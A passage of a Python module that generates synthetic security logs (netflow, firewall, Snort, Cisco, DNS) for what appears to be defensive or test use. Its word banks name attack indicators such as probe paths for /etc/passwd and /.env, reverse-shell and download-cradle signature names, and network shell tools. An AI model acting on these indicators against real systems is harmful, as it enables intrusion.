"""
synthforge/generators.py
All word banks, utility functions, and synthetic data generators.
To add a new generator: add a static method to SynthForgeGenerators,
then register it in config.DISPATCH.
"""

import random
import string
import datetime
import time
import hashlib
import os
import uuid

# ─────────────────────────────────────────────────────────────────────────────
#  WORD BANKS  (extend freely — these drive all synthetic data)
# ─────────────────────────────────────────────────────────────────────────────

FIRST_NAMES = [
    "James","Maria","Chen","Aisha","Robert","Sarah","Kevin","Priya",
    "Michael","Fatima","David","Elena","Carlos","Yuki","Ahmed","Lisa",
    "Marcus","Nadia","Tyler","Zoe","Brandon","Mei","Jordan","Layla",
]
LAST_NAMES = [
    "Smith","Johnson","Williams","Brown","Jones","Garcia","Miller",
    "Davis","Wilson","Moore","Taylor","Anderson","Thomas","Jackson",
    "White","Harris","Martin","Thompson","Lee","Walker","Chen","Kim",
    "Patel","Singh","Nguyen","Martinez","Robinson","Clark","Lewis",
]
DOMAINS = [
    "acme-corp.com","globaltech.io","nexusdefense.mil","stellarops.net",
    "ironclad-sys.com","vortexdata.biz","quantumbridge.gov","cyphernode.io",
    "northstarsec.com","redmount-tech.com","blackironllc.net","zeropulse.io",
]
ORG_NAMES = [
    "Acme Corporation","Global Technologies Inc","Nexus Defense Systems",
    "Stellar Operations LLC","IronClad Systems","Vortex Data Corp",
    "Quantum Bridge Solutions","Cypher Node Inc","North Star Security",
    "Red Mount Technologies","Black Iron LLC","Zero Pulse Systems",
    "Atlas Defense Group","Horizon Federal Solutions","Apex Cyber Inc",
]
CITIES = [
    "Arlington","Bethesda","Reston","Herndon","McLean","Tysons","Falls Church",
    "Rockville","Silver Spring","Annapolis","Columbia","Laurel","Alexandria",
    "Springfield","Fairfax","Stafford","Fredericksburg","Richmond","Norfolk",
]
STATES   = ["VA","MD","DC","TX","CA","FL","NY","GA","WA","CO","NC","PA"]
COUNTRIES = [
    "United States","China","Russia","Iran","North Korea","Israel","UK",
    "Germany","France","Ukraine","Brazil","India","Pakistan","Australia",
]
THREAT_ACTORS = [
    "APT28","APT29","APT41","Lazarus Group","Carbanak","FIN7","Sandworm",
    "Turla","Cozy Bear","Fancy Bear","Volt Typhoon","Hafnium","DarkSide",
    "REvil","BlackCat","LockBit","Cl0p","Scattered Spider","UNC2452",
]
MALWARE_FAMILIES = [
    "Emotet","TrickBot","Ryuk","Cobalt Strike","Mimikatz","Empire",
    "Metasploit","Meterpreter","njRAT","AsyncRAT","RedLine","Raccoon",
    "BlackMatter","Conti","Cuba","Qakbot","IcedID","Ursnif","Dridex",
    "SocGholish","Gh0st RAT","PlugX","Poison Ivy","DarkComet","BitRAT",
]
CVE_PRODUCTS = [
    "Apache Log4j","Microsoft Exchange","VMware ESXi","Cisco IOS",
    "OpenSSL","Windows Print Spooler","ProxyLogon","Confluence","GitLab",
    "Fortinet FortiOS","Citrix Gateway","F5 BIG-IP","SolarWinds Orion",
    "Pulse Secure VPN","Zoho ManageEngine","Oracle WebLogic","Drupal","Joomla",
]
PROCESSES_WIN = [
    "svchost.exe","lsass.exe","explorer.exe","cmd.exe","powershell.exe",
    "wscript.exe","cscript.exe","mshta.exe","rundll32.exe","regsvr32.exe",
    "wmic.exe","certutil.exe","bitsadmin.exe","msiexec.exe","taskeng.exe",
    "conhost.exe","spoolsv.exe","csrss.exe","winlogon.exe","services.exe",
    "taskhostw.exe","backgroundtaskhost.exe","sihost.exe","ctfmon.exe",
]
PROCESSES_LIN = [
    "bash","sh","python3","python","perl","ruby","nc","ncat","curl","wget",
    "ssh","sshd","sudo","su","cron","systemd","rsyslog","apache2","nginx",
    "mysqld","postgres","redis-server","docker","containerd","kubelet",
]
SYSMON_EVENTS = {
    1:"Process Creation", 2:"File Creation Time", 3:"Network Connection",
    4:"Sysmon Service State", 5:"Process Terminated", 6:"Driver Loaded",
    7:"Image Loaded", 8:"CreateRemoteThread", 9:"RawAccessRead",
    10:"ProcessAccess", 11:"FileCreate", 12:"RegistryEvent",
    13:"RegistryValue", 15:"FileCreateStreamHash", 17:"PipeEvent",
    22:"DNS Query", 23:"FileDelete", 25:"ProcessTampering",
}
WIN_EVENT_IDS = {
    4624:"An account was successfully logged on",
    4625:"An account failed to log on",
    4634:"An account was logged off",
    4648:"A logon was attempted using explicit credentials",
    4656:"A handle to an object was requested",
    4657:"A registry value was modified",
    4663:"An attempt was made to access an object",
    4672:"Special privileges assigned to new logon",
    4688:"A new process has been created",
    4697:"A service was installed in the system",
    4698:"A scheduled task was created",
    4699:"A scheduled task was deleted",
    4700:"A scheduled task was enabled",
    4702:"A scheduled task was updated",
    4719:"System audit policy was changed",
    4720:"A user account was created",
    4722:"A user account was enabled",
    4724:"An attempt was made to reset an account's password",
    4726:"A user account was deleted",
    4728:"A member was added to a security-enabled global group",
    4732:"A member was added to a security-enabled local group",
    4740:"A user account was locked out",
    4756:"A member was added to a security-enabled universal group",
    4768:"A Kerberos authentication ticket was requested",
    4769:"A Kerberos service ticket was requested",
    4771:"Kerberos pre-authentication failed",
    4776:"The computer attempted to validate credentials for an account",
    4798:"A user's local group membership was enumerated",
    4799:"A security-enabled local group membership was enumerated",
    5140:"A network share object was accessed",
    5156:"The Windows Filtering Platform has permitted a connection",
    5158:"The Windows Filtering Platform has permitted a bind to a local port",
    7034:"A service terminated unexpectedly",
    7036:"A service entered the running/stopped state",
    7040:"The start type of a service was changed",
    7045:"A new service was installed in the system",
}
LOGON_TYPES = {
    2:"Interactive", 3:"Network", 4:"Batch", 5:"Service",
    7:"Unlock", 8:"NetworkCleartext", 9:"NewCredentials",
    10:"RemoteInteractive", 11:"CachedInteractive",
}
CISCO_MNEMONICS = [
    "SEC_LOGIN-5-LOGIN_SUCCESS","SEC_LOGIN-4-LOGIN_FAILED",
    "LINEPROTO-5-UPDOWN","SYS-5-RESTART","SYS-5-CONFIG_I",
    "OSPF-5-ADJCHG","BGP-5-ADJCHANGE","LINK-3-UPDOWN",
    "CDP-4-NATIVE_VLAN_MISMATCH","AAA-3-ACCT_LOW_MEM",
    "SYS-3-CPUHOG","IP-4-DUPADDR","DHCP-6-ADDRESS_ASSIGN",
    "FW-6-SESS_AUDIT_TRAIL","FW-6-DROP_PKT","IDS-4-SIG_MATCHED",
    "AUTHMGR-5-SUCCESS","DOT1X-5-SUCCESS","MAB-5-SUCCESS",
]
CRON_JOBS = [
    "/usr/bin/updatedb","/usr/bin/apt-get update","/usr/sbin/logrotate",
    "/usr/bin/find /tmp -type f -delete","/usr/bin/rsync -avz /data /backup",
    "/usr/bin/certbot renew","/usr/sbin/ntpdate -u pool.ntp.org",
    "/usr/bin/python3 /opt/scripts/monitor.py","/bin/sh /usr/local/bin/backup.sh",
]
MAC_SUBSYSTEMS = [
    "com.apple.security","com.apple.SystemConfiguration","com.apple.authd",
    "com.apple.loginwindow","com.apple.WindowServer","com.apple.xpc.activity",
    "com.apple.networkd","com.apple.mDNSResponder","com.apple.sandbox",
    "com.apple.kernel","com.apple.launchd",
]
HTTP_METHODS  = ["GET","POST","PUT","DELETE","PATCH","HEAD","OPTIONS"]
HTTP_PATHS    = [
    "/","index.html","/login","/admin","/api/v1/users","/api/v2/data",
    "/wp-login.php","/wp-admin/","/phpmyadmin/","/api/health",
    "/static/js/main.js","/images/logo.png","/robots.txt","/sitemap.xml",
    "/.env","/.git/config","/etc/passwd","/admin/config.php",
    "/cgi-bin/test.cgi","/xmlrpc.php","/.htaccess","/backup.zip",
]
HTTP_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
    "curl/7.68.0","python-requests/2.28.1","Wget/1.20.3",
    "Googlebot/2.1 (+http://www.google.com/bot.html)",
    "Masscan/1.3","Nikto/2.1.6","sqlmap/1.7.2","nmap scripting engine",
    "Go-http-client/1.1","libwww-perl/6.57","zgrab/0.x",
]
HTTP_CODES    = [200,200,200,200,301,302,304,400,401,403,404,404,404,500,502,503]
SERVICES_COMMON = [
    "ssh","http","https","ftp","smtp","dns","dhcp","rdp","smb","ldap",
    "kerberos","nfs","mysql","postgres","redis","mongodb","elasticsearch",
    "vnc","telnet","snmp","syslog","ntp","bgp","ospf","tftp",
]
PROTOCOLS   = ["TCP","UDP","ICMP","ICMPv6","GRE","ESP","AH","OSPF","BGP","EIGRP"]
TCP_FLAGS   = [
    "SYN","SYN-ACK","ACK","FIN","RST","PSH-ACK","URG","FIN-ACK",
    "SYN-FIN","RST-ACK","NULL","XMAS","FIN-PSH-URG",
]
SNORT_CLASSES = [
    "attempted-admin","attempted-user","policy-violation","shellcode-detect",
    "successful-admin","successful-user","trojan-activity",
    "unusual-client-port-connection","web-application-attack","network-scan",
    "denial-of-service","misc-attack","system-call-detect","string-detect",
    "protocol-command-decode","bad-unknown","default-login-attempt",
]
SNORT_MSGS = [
    "ET SCAN Nmap Scripting Engine User-Agent Detected",
    "ET TROJAN Cobalt Strike Beacon Observed",
    "ET MALWARE Suspicious PowerShell Download Cradle",
    "ET EXPLOIT Apache Log4j RCE Inbound Attempt",
    "ET SCAN Masscan User-Agent Detected",
    "GPL EXPLOIT RCPT TO overflow",
    "ET POLICY Tor2web Traffic",
    "ET INFO Suspicious Empty SSL Certificate",
    "ET DOS LOIC HTTP GET Flood",
    "ET TROJAN Emotet C2 Checkin",
    "ET SCAN SSH Brute Force Login Attempt",
    "ET SHELLCODE x86 NOOP Sled",
    "ET EXPLOIT SMB EternalBlue Probe",
    "ET MALWARE Meterpreter or Other Reverse Shell",
    "ET WEB_SERVER SQL Injection Attempt UNION SELECT",
    "ET WEB_SERVER XSS Attempt",
    "ET SCAN Rapid UDP Port Scan",
    "ET TROJAN LockBit Ransomware Beacon",
    "ET TROJAN Lazarus Group C2",
    "ET HUNTING Suspicious PowerShell Empire Activity",
]
NIST_CONTROLS = [
    "AC-1","AC-2","AC-3","AC-4","AC-5","AC-6","AC-7","AC-8","AC-11",
    "AC-12","AC-14","AC-17","AC-18","AC-19","AC-20","AT-1","AT-2",
    "AT-3","AT-4","AU-1","AU-2","AU-3","AU-6","AU-9","AU-11","AU-12",
    "CA-1","CA-2","CA-3","CA-5","CA-6","CA-7","CA-9","CM-1","CM-2",
    "CM-3","CM-4","CM-5","CM-6","CM-7","CM-8","CM-9","CM-10","CM-11",
    "IA-1","IA-2","IA-3","IA-4","IA-5","IA-6","IA-7","IA-8","IA-11",
    "IR-1","IR-2","IR-3","IR-4","IR-5","IR-6","IR-7","IR-8","MA-1",
    "MA-2","MA-3","MA-4","MA-5","MA-6","MP-1","MP-2","MP-3","MP-4",
    "MP-5","MP-6","MP-7","PE-1","PE-2","PE-3","PE-4","PE-5","PE-6",
    "PE-8","PE-9","PE-10","PE-11","PE-12","PE-13","PE-14","PE-15",
    "PL-1","PL-2","PL-4","PL-8","PS-1","PS-2","PS-3","PS-4","PS-5",
    "PS-6","PS-7","PS-8","RA-1","RA-2","RA-3","RA-5","SA-1","SA-2",
    "SA-3","SA-4","SA-5","SA-8","SA-9","SA-10","SA-11","SC-1","SC-5",
    "SC-7","SC-8","SC-12","SC-13","SC-15","SC-17","SC-18","SC-19",
    "SC-20","SC-21","SC-22","SC-23","SC-28","SC-39","SI-1","SI-2",
    "SI-3","SI-4","SI-5","SI-6","SI-7","SI-8","SI-10","SI-12","SI-16",
]
AWS_SERVICES  = [
    "EC2","S3","IAM","RDS","Lambda","ECS","EKS","CloudTrail","CloudWatch",
    "GuardDuty","SecurityHub","Config","VPC","Route53","SES","SNS","SQS",
    "DynamoDB","ElastiCache","Redshift","Glue","Athena","EMR","Sagemaker",
]
AWS_REGIONS = [
    "us-east-1","us-east-2","us-west-1","us-west-2","eu-west-1",
    "eu-central-1","ap-southeast-1","ap-northeast-1",
    "us-gov-east-1","us-gov-west-1",
]
K8S_NAMESPACES = [
    "default","kube-system","kube-public","monitoring","ingress-nginx",
    "cert-manager","istio-system","production","staging","security","logging",
]
K8S_EVENTS = [
    "Created","Started","Pulled","Scheduled","FailedScheduling","OOMKilled",
    "Evicted","Killing","BackOff","Unhealthy","NodeNotReady","ImagePullBackOff",
]
REGISTRY_KEYS = [
    r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
    r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce",
    r"HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
    r"HKLM\SYSTEM\CurrentControlSet\Services",
    r"HKLM\SOFTWARE\Classes\CLSID",
    r"HKCU\SOFTWARE\Microsoft\Internet Explorer\Main",
    r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon",
    r"HKCU\Environment",
    r"HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs",
    r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options",
]
VPN_PROTOCOLS  = ["IKEv2","IKEv1","OpenVPN","WireGuard","L2TP/IPSec","PPTP","SSTP"]
HASH_TYPES     = ["md5","sha1","sha256","sha512","ssdeep","tlsh","imphash"]
SECRET_TYPES   = [
    "AWS_ACCESS_KEY","GITHUB_TOKEN","SLACK_WEBHOOK","STRIPE_SECRET",
    "PRIVATE_KEY_PEM","DATABASE_PASSWORD","JWT_SECRET","API_KEY",
    "SSH_PRIVATE_KEY","AZURE_CLIENT_SECRET","GCP_SERVICE_ACCOUNT",
]
VENDOR_TIERS         = ["Critical","High","Medium","Low"]
COMPLIANCE_STATUSES  = ["Implemented","Partially Implemented","Planned","Not Implemented","Not Applicable"]
POAM_STATUSES        = ["Open","In Progress","Completed","Delayed","Risk Accepted","False Positive"]
SEVERITY_LEVELS      = ["Critical","High","Medium","Low","Informational"]
CLEARANCE_LEVELS     = ["Unclassified","CUI","Secret","Top Secret","TS/SCI","TS/SCI+SAP"]


# ─────────────────────────────────────────────────────────────────────────────
#  UTILITY FUNCTIONS
# ─────────────────────────────────────────────────────────────────────────────

def rand_ip(private: bool = False) -> str:
    if private:
        pfx = random.choice(["10", "172", "192.168"])
        if pfx == "10":
            return f"10.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
        elif pfx == "172":
            return f"172.{random.randint(16,31)}.{random.randint(0,255)}.{random.randint(1,254)}"
        else:
            return f"192.168.{random.randint(0,255)}.{random.randint(1,254)}"
    else:
        while True:
            a = random.randint(1, 223)
            if a not in (10, 127, 169, 172, 192):
                return f"{a}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"


def rand_mac() -> str:
    return ":".join(f"{random.randint(0,255):02x}" for _ in range(6))


def rand_hash(type_: str = "sha256") -> str:
    sizes = {"md5": 16, "sha1": 20, "sha256": 32, "sha512": 64, "imphash": 16}
    algo  = type_ if type_ not in ("ssdeep", "tlsh", "imphash") else "md5"
    sz    = sizes.get(type_, 32)
    return hashlib.new(algo, os.urandom(sz)).hexdigest()


def rand_domain(tld: str = None) -> str:
    words = [
        "secure","cyber","iron","vault","ghost","zero","apex","nexus",
        "shadow","forge","storm","titan","echo","pulse","vector",
        "matrix","cipher","node",
    ]
    tld = tld or random.choice([".com",".net",".io",".org",".biz",".gov",".mil",".ru",".cn",".ir"])
    return random.choice(words) + random.choice(["tech","sys","data","ops","net","labs",""]) + tld


def rand_url() -> str:
    return f"{random.choice(['http://','https://'])}{rand_domain()}{random.choice(HTTP_PATHS)}"


def rand_port(type_: str = "any") -> int:
    if type_ == "well_known":  return random.randint(1, 1023)
    if type_ == "registered":  return random.randint(1024, 49151)
    if type_ == "ephemeral":   return random.randint(49152, 65535)
    return random.randint(1, 65535)


def rand_ts(days_back: int = 90, fmt: str = "%Y-%m-%dT%H:%M:%S.%fZ") -> str:
    base  = datetime.datetime.now(datetime.timezone.utc) - datetime.timedelta(days=days_back)
    delta = datetime.timedelta(seconds=random.randint(0, days_back * 86400))
    return (base + delta).strftime(fmt)


def rand_ts_unix(days_back: int = 90) -> int:
    base = time.time() - (days_back * 86400)
    return int(base + random.random() * days_back * 86400)


def rand_name() -> str:
    return f"{random.choice(FIRST_NAMES)} {random.choice(LAST_NAMES)}"


def rand_email(name: str = None, domain: str = None) -> str:
    if not name:
        name = rand_name()
    parts = name.split(" ", 1)
    fn, ln = parts[0], parts[1] if len(parts) > 1 else "user"
    d = domain or random.choice(DOMAINS)
    patterns = [
        f"{fn.lower()}.{ln.lower()}",
        f"{fn.lower()[0]}{ln.lower()}",
        f"{fn.lower()}{random.randint(1,99)}",
        f"{ln.lower()}.{fn.lower()}",
    ]
    return f"{random.choice(patterns)}@{d}"


def rand_username(name: str = None) -> str:
    if not name:
        name = rand_name()
    parts = name.split(" ", 1)
    fn, ln = parts[0], parts[1] if len(parts) > 1 else "user"
    patterns = [
        f"{fn.lower()[0]}{ln.lower()}",
        f"{fn.lower()}_{ln.lower()}",
        f"{ln.lower()}{fn.lower()[0]}",
        f"{fn.lower()}.{ln.lower()}",
        f"{fn.lower()}{random.randint(100,9999)}",
    ]
    return random.choice(patterns)


def rand_hostname(os_type: str = "windows") -> str:
    if os_type == "windows":
        prefix = random.choice(["DESKTOP","WORKSTATION","LAPTOP","SERVER","DC","WS","PC","VM"])
        suffix = "".join(random.choices(string.ascii_uppercase + string.digits, k=6))
        return f"{prefix}-{suffix}"
    elif os_type == "linux":
        words = ["prod","dev","staging","web","db","app","monitor","siem","proxy","fw"]
        return f"{random.choice(words)}-{random.randint(1,99):02d}"
    else:
        return f"MacBook-Pro-{rand_name().split()[1]}"


def rand_cve() -> str:
    return f"CVE-{random.randint(2018,2024)}-{random.randint(1000,99999)}"


def rand_sid() -> str:
    return (
        f"S-1-5-21-{random.randint(1000000000,9999999999)}"
        f"-{random.randint(1000000000,9999999999)}"
        f"-{random.randint(1000000000,9999999999)}"
        f"-{random.randint(1000,9999)}"
    )


def rand_guid() -> str:
    return str(uuid.uuid4()).upper()


# ─────────────────────────────────────────────────────────────────────────────
#  GENERATORS
# ─────────────────────────────────────────────────────────────────────────────

class SynthForgeGenerators:
    """
    All synthetic data generators.

    Each method returns a plain dict with no callable values.
    To add a new generator:
      1. Add a @staticmethod here that returns a dict.
      2. Register it in config.DISPATCH.
    """

    # ══════ NETWORK ══════════════════════════════════════════════════════════

    @staticmethod
    def pcap_record() -> dict:
        proto = random.choice(["TCP", "UDP", "ICMP"])
        src_ip, dst_ip = random.choice([rand_ip(private=True), rand_ip()]), random.choice([rand_ip(private=True), rand_ip()])
        src_port, dst_port = rand_port("ephemeral"), (rand_port("well_known") if random.random() < 0.7 else rand_port())
        length = random.randint(40, 1500)
        ttl    = random.choice([32, 64, 128, 255])
        flags  = random.choice(TCP_FLAGS) if proto == "TCP" else "-"
        return {
            "frame_number": random.randint(1, 9999999),
            "timestamp": rand_ts(fmt="%Y-%m-%d %H:%M:%S.%f"),
            "src_ip": src_ip, "dst_ip": dst_ip,
            "src_port": src_port, "dst_port": dst_port,
            "protocol": proto, "length_bytes": length,
            "ttl": ttl, "flags": flags,
            "checksum": f"0x{random.randint(0,65535):04x}",
            "info": f"{proto} {src_ip}:{src_port} -> {dst_ip}:{dst_port} Len={length}",
        }

    @staticmethod
    def netflow_record() -> dict:
        start_unix = rand_ts_unix(30)
        duration   = random.randint(1, 3600)
        proto      = random.choice([6, 17, 1])
        return {
            "flow_start": datetime.datetime.utcfromtimestamp(start_unix).strftime("%Y-%m-%dT%H:%M:%SZ"),
            "flow_end":   datetime.datetime.utcfromtimestamp(start_unix + duration).strftime("%Y-%m-%dT%H:%M:%SZ"),
            "duration_sec": duration,
            "src_ip": rand_ip(), "src_port": rand_port("ephemeral"),
            "dst_ip": rand_ip(), "dst_port": rand_port("well_known"),
            "protocol_num": proto,
            "protocol_name": {6:"TCP",17:"UDP",1:"ICMP"}.get(proto, "OTHER"),
            "packets": random.randint(1, 50000),
            "bytes": random.randint(40, 500_000_000),
            "tcp_flags": random.choice(["0x002","0x018","0x011","0x004","0x010"]),
            "tos": random.choice([0, 8, 16, 24, 32]),
            "input_interface":  f"Gi{random.randint(0,3)}/{random.randint(0,23)}",
            "output_interface": f"Gi{random.randint(0,3)}/{random.randint(0,23)}",
            "src_as": random.randint(100, 65000),
            "dst_as": random.randint(100, 65000),
            "exporter_ip": rand_ip(private=True),
            "sensor_id": f"sensor-{random.randint(1,20):02d}",
        }

    @staticmethod
    def snort_alert() -> dict:
        return {
            "timestamp": rand_ts(fmt="%m/%d/%Y-%H:%M:%S.%f"),
            "sensor": f"ids-sensor-{random.randint(1,10):02d}",
            "action": random.choice(["Alert","Drop","Block"]),
            "classification": random.choice(SNORT_CLASSES),
            "priority": random.randint(1, 4),
            "message": random.choice(SNORT_MSGS),
            "protocol": random.choice(["TCP","UDP","ICMP"]),
            "src_ip": rand_ip(), "src_port": rand_port(),
            "dst_ip": rand_ip(private=True), "dst_port": rand_port("well_known"),
            "sid": random.randint(1000000, 9999999),
            "rev": random.randint(1, 10),
            "gid": 1,
            "rule_set": random.choice(["emerging-threats","snort-community","local-rules","talos"]),
            "xref": f"url,{rand_url()}",
        }

    @staticmethod
    def fw_iptables() -> dict:
        action = random.choice(["ACCEPT","DROP","REJECT","LOG"])
        proto  = random.choice(["tcp","udp","icmp"])
        src_ip = rand_ip()
        dst_ip = rand_ip(private=True)
        src_port = rand_port("ephemeral")
        dst_port = rand_port("well_known")
        host   = rand_hostname("linux")
        chain  = random.choice(["INPUT","OUTPUT","FORWARD"])
        length = random.randint(40, 1500)
        ts     = rand_ts(fmt="%b %d %H:%M:%S")
        in_if  = random.choice(["eth0","eth1","ens3","ens192","bond0"])
        out_if = random.choice(["eth0","eth1","ens3","ens192","bond0"])
        kernel_time = f"{random.uniform(1000, 99999):.6f}"
        raw = (
            f"{ts} {host} kernel: [{kernel_time}] "
            f"[{chain}] {action} IN={in_if} OUT={out_if} "
            f"SRC={src_ip} DST={dst_ip} PROTO={proto.upper()} "
            f"SPT={src_port} DPT={dst_port} LEN={length}"
        )
        return {
            "timestamp": ts, "hostname": host,
            "chain": chain, "action": action,
            "in_interface": in_if, "out_interface": out_if,
            "mac": rand_mac(),
            "src_ip": src_ip, "dst_ip": dst_ip,
            "src_port": src_port, "dst_port": dst_port,
            "protocol": proto, "length": length,
            "ttl": random.randint(1, 128), "tos": "0x00",
            "window": random.randint(1024, 65535),
            "raw": raw,
        }

    @staticmethod
    def fw_cisco_asa() -> dict:
        action   = random.choice(["Built","Teardown","Denied","Permitted"])
        proto    = random.choice(["tcp","udp","icmp"])
        src_ip   = rand_ip()
        dst_ip   = rand_ip(private=True)
        msg_id   = random.choice([106001,106006,302013,302014,302015,302016,
                                   106023,106100,302020,710005,713228,716001])
        ts       = rand_ts(fmt="%b %d %Y %H:%M:%S")
        hostname = f"ASA-{random.randint(1,5):02d}"
        src_port = rand_port("ephemeral")
        dst_port = rand_port("well_known")
        src_if   = random.choice(["outside","inside","dmz","mgmt"])
        dst_if   = random.choice(["outside","inside","dmz","mgmt"])
        raw = (
            f"{ts} {hostname} %ASA-6-{msg_id}: "
            f"{action} {proto} src {src_if}:{src_ip}/{src_port} "
            f"dst {dst_if}:{dst_ip}/{dst_port}"
        )
        return {
            "timestamp": ts, "hostname": hostname,
            "message_id": msg_id, "action": action, "protocol": proto,
            "src_interface": src_if, "dst_interface": dst_if,
            "src_ip": src_ip, "src_port": src_port,
            "dst_ip": dst_ip, "dst_port": dst_port,
            "bytes_in": random.randint(0, 10_000_000),
            "bytes_out": random.randint(0, 10_000_000),
            "duration": f"{random.randint(0,23):02d}:{random.randint(0,59):02d}:{random.randint(0,59):02d}",
            "connection_id": random.randint(100000, 9999999),
            "reason": random.choice(["TCP FINs","TCP Reset-I","TCP Reset-O","Conn-timeout","User-reset",""]),
            "raw": raw,
        }

    @staticmethod
    def fw_paloalto() -> dict:
        return {
            "receive_time": rand_ts(fmt="%Y/%m/%d %H:%M:%S"),
            "serial": f"0{random.randint(10000000000,99999999999)}",
            "type": random.choice(["TRAFFIC","THREAT","SYSTEM","CONFIG"]),
            "subtype": random.choice(["start","end","drop","deny"]),
            "src_ip": rand_ip(), "dst_ip": rand_ip(private=True),
            "nat_src_ip": rand_ip(private=True), "nat_dst_ip": rand_ip(private=True),
            "src_port": rand_port("ephemeral"), "dst_port": rand_port("well_known"),
            "nat_src_port": rand_port("ephemeral"), "nat_dst_port": rand_port("well_known"),
            "application": random.choice(["web-browsing","ssl","dns","smtp","ssh","rdp","msrpc","smb"]),
            "src_zone": random.choice(["untrust","trust","dmz","vpn"]),
            "dst_zone": random.choice(["untrust","trust","dmz","vpn"]),
            "rule": f"rule-{random.randint(1,50):02d}",
            "action": random.choice(["allow","deny","drop","reset-client","reset-server"]),
            "bytes_sent": random.randint(0, 50_000_000),
            "bytes_recv": random.randint(0, 50_000_000),
            "packets_sent": random.randint(1, 10000),
            "packets_recv": random.randint(1, 10000),
            "threat_id": random.randint(10000, 99999),
            "threat_name": random.choice(SNORT_MSGS),
            "severity": random.choice(["critical","high","medium","low","informational"]),
            "flags": random.choice(["0x400000","0x000000","0x400019"]),
        }

    @staticmethod
    def fw_fortinet() -> dict:
        return {
            "date": rand_ts(fmt="%Y-%m-%d"),
            "time": rand_ts(fmt="%H:%M:%S"),
            "devname": f"FortiGate-{random.randint(100,999)}",
            "devid": f"FGT{random.randint(1000000000,9999999999)}",
            "logid": f"00{random.randint(1000,9999)}",
            "type": random.choice(["traffic","utm","event","security"]),
            "subtype": random.choice(["forward","local","sniffer","multicast"]),
            "level": random.choice(["emergency","alert","critical","error","warning","notice","information","debug"]),
            "vd": "root",
            "srcip": rand_ip(), "srcport": rand_port("ephemeral"),
            "dstip": rand_ip(private=True), "dstport": rand_port("well_known"),
            "srcintf": f"port{random.randint(1,8)}", "dstintf": f"port{random.randint(1,8)}",
            "policyid": random.randint(1, 200),
            "sessionid": random.randint(100000, 9999999),
            "proto": random.randint(1, 254),
            "action": random.choice(["accept","deny","drop","ip-conn","close"]),
            "sentbyte": random.randint(0, 50_000_000),
            "rcvdbyte": random.randint(0, 50_000_000),
            "sentpkt": random.randint(1, 50000),
            "appcat": random.choice(["Web.Client","Network.Service","Business","General.Interest","Unscanned"]),
            "app": random.choice(["HTTP","HTTPS","DNS","SSH","RDP","SMB","FTP","SMTP"]),
        }

    @staticmethod
    def fw_pfsense() -> dict:
        return {
            "timestamp": rand_ts(fmt="%b %d %H:%M:%S"),
            "hostname": f"pfsense-{random.randint(1,5):02d}",
            "rule_number": random.randint(1, 500),
            "sub_rule_number": random.randint(1, 10),
            "anchor": "", "tracker": str(random.randint(1000000000, 9999999999)),
            "interface": random.choice(["em0","em1","igb0","igb1","vtnet0"]),
            "reason": random.choice(["match","bad-offset","fragment","short","normalize","memory","bad-timestamp"]),
            "action": random.choice(["pass","block","reject"]),
            "direction": random.choice(["in","out"]),
            "ip_version": random.choice([4, 6]),
            "tos": f"0x{random.randint(0,255):02x}",
            "ttl": random.randint(1, 255),
            "protocol": random.choice(["tcp","udp","icmp"]),
            "src_ip": rand_ip(), "dst_ip": rand_ip(private=True),
            "src_port": rand_port("ephemeral"), "dst_port": rand_port("well_known"),
            "data_length": random.randint(0, 1460),
            "tcp_flags": random.choice(["SA","S","FA","PA","A","RA","FR","SE"]),
        }

    @staticmethod
    def net_device_cisco() -> dict:
        ts       = rand_ts(fmt="%b %d %H:%M:%S")
        host     = f"rtr-{random.randint(1,20):02d}.{random.choice(DOMAINS)}"
        seq      = random.randint(1, 9999999)
        mnemonic = random.choice(CISCO_MNEMONICS)
        iface    = f"GigabitEthernet{random.randint(0,3)}/{random.randint(0,23)}"
        msg_map  = {
            "SEC_LOGIN-5-LOGIN_SUCCESS": f"Login Success [user: {rand_username()}] [Source: {rand_ip()}] [localport: 22] at {ts}",
            "SEC_LOGIN-4-LOGIN_FAILED":  f"Login Failure [user: {rand_username()}] [Source: {rand_ip()}] [localport: 22] at {ts}",
            "LINEPROTO-5-UPDOWN":        f"Line protocol on Interface {iface}, changed state to {'up' if random.random()>.3 else 'down'}",
            "SYS-5-RESTART":             f"System restarted -- Cisco IOS Software, Version {random.randint(15,17)}.{random.randint(0,9)}",
            "LINK-3-UPDOWN":             f"Interface {iface}, changed state to {'up' if random.random()>.2 else 'down'}",
            "OSPF-5-ADJCHG":             f"Process {random.randint(1,10)}, Nbr {rand_ip(private=True)} on {iface} from LOADING to FULL",
            "BGP-5-ADJCHANGE":           f"neighbor {rand_ip()} {'Up' if random.random()>.3 else 'Down'}",
            "IDS-4-SIG_MATCHED":         f"Sig:{random.randint(1000,9999)} Subsig:0 Sev:{random.randint(1,5)} from {rand_ip()} to {rand_ip(private=True)}",
        }
        msg = msg_map.get(mnemonic, f"Interface {iface} status changed")
        raw = f"{ts} {host} {seq}: *{ts}: %{mnemonic}: {msg}"
        return {
            "timestamp": ts, "hostname": host, "sequence": seq,
            "facility": random.randint(0, 23), "severity_num": random.randint(0, 7),
            "mnemonic": mnemonic, "message": msg, "raw": raw,
        }

    @staticmethod
    def dns_log() -> dict:
        qname = rand_domain() if random.random() > .3 else random.choice([
            f"{rand_username()}.{random.choice(DOMAINS)}",
            "update.microsoft.com", "ocsp.digicert.com", "time.windows.com",
            f"{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}.in-addr.arpa",
        ])
        return {
            "timestamp": rand_ts(fmt="%Y-%m-%dT%H:%M:%S.%fZ"),
            "client_ip": rand_ip(private=True), "client_port": rand_port("ephemeral"),
            "server_ip": rand_ip(private=True),
            "protocol": random.choice(["UDP","TCP"]),
            "query_id": random.randint(0, 65535),
            "query_name": qname,
            "query_type": random.choice(["A","AAAA","MX","NS","CNAME","TXT","PTR","SOA","SRV","ANY"]),
            "query_class": "IN",
            "response_code": random.choice(["NOERROR","NXDOMAIN","SERVFAIL","REFUSED","FORMERR"]),
